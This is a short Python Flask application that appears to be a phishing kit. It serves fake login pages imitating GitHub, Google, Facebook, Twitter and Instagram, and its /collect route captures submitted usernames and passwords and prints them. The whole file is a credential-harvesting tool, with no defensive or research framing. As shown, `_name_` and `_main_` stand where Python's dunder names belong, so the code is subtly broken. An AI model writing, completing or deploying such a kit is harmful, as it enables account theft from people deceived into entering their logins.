from flask import Flask, request, render_template
import requests

app = Flask(_name_)

@app.route('/', methods=['GET'])
def select_site():
    return render_template('select.html')

@app.route('/login', methods=['POST'])
def login():
    site = request.form['site']
    if site == 'github':
        return render_template('github.html')
    elif site == 'google':
        return render_template('google.html')
    elif site == 'facebook':
        return render_template('facebook.html')
    elif site == 'twitter':
        return render_template('twitter.html')
    elif site == 'instagram':
        return render_template('instagram.html')
    else:
        return 'Site not found', 404

@app.route('/collect', methods=['POST'])
def collect():
    username = request.form['username']
    password = request.form['password']
    site = request.form['site']
    print(f'Site: {site}, Username: {username}, Password: {password}')
    return 'Credentials received!'

if _name_ == '_main_':
    app.run(host='0.0.0.0', port=80)
